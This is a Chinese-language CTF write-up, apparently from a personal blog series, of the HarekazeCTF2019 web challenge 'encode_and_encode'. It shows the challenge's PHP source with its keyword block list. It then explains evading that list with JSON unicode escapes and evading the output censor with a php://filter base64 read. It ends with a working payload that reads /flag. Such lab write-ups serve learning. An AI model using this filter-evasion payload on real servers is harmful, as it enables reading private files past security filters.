---
title: "[HarekazeCTF2019]encode_and_encode"
category: "笔记"
date: "2024-07-13T10:34:00+08:00"
slug: "harekazectf2019-encode-and-encode"
excerpt: "json绕过，waf绕过"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 4
image: "/assets/template/hero-poems.webp"
cardPosition: "50% 50%"
---

## json绕过，waf绕过

打开之后可以直接看到源码

```php
 <?php
error_reporting(0);

if (isset($_GET['source'])) {
  show_source(__FILE__);
  exit();
}

function is_valid($str) {
  $banword = [
    // no path traversal
    '\.\.',
    // no stream wrapper
    '(php|file|glob|data|tp|zip|zlib|phar):',
    // no data exfiltration
    'flag'
  ];
  $regexp = '/' . implode('|', $banword) . '/i';
  if (preg_match($regexp, $str)) {
    return false;
  }
  return true;
}

$body = file_get_contents('php://input');
$json = json_decode($body, true);

if (is_valid($body) && isset($json) && isset($json['page'])) {
  $page = $json['page'];
  $content = file_get_contents($page);
  if (!$content || !is_valid($content)) {
    $content = "<p>not found</p>\n";
  }
} else {
  $content = '<p>invalid request</p>';
}

// no data exfiltration!!!
$content = preg_replace('/HarekazeCTF\{.+\}/i', 'HarekazeCTF{&lt;censored&gt;}', $content);
echo json_encode(['content' => $content]);
```

可以看到

![](/assets/legacy/1b262b70f746.webp)

入手点在这里但是有两层walf

![](/assets/legacy/0821e0d16441.webp)

![](/assets/legacy/1c457972368d.webp)

一个是对注入有walf一个是对输出结果会进行替换，这里用到了json\_decode的特性，他会对\\uxx进行转义，也就是说我们只要进行unicode进行编码就可以传入，
但是这里还有一个输出的waf，我们可以直接用base64过滤器进行访问给内容加密，这样就可以正常输出正确的base值，现在只需要传参即可

![](/assets/legacy/b5b89899b0a7.webp)

```
php://filter/read=convert.base64-encode/resource=/flag
{"page":"\u0070\u0068\u0070\u003a\u002f\u002f\u0066\u0069\u006c\u0074\u0065\u0072\u002f\u0072\u0065\u0061\u0064\u003d\u0063\u006f\u006e\u0076\u0065\u0072\u0074\u002e\u0062\u0061\u0073\u0065\u0036\u0034\u002d\u0065\u006e\u0063\u006f\u0064\u0065\u002f\u0072\u0065\u0073\u006f\u0075\u0072\u0063\u0065\u003d\u002f\u0066\u006c\u0061\u0067"}
```

![](/assets/legacy/7debf1c4e4f4.webp)
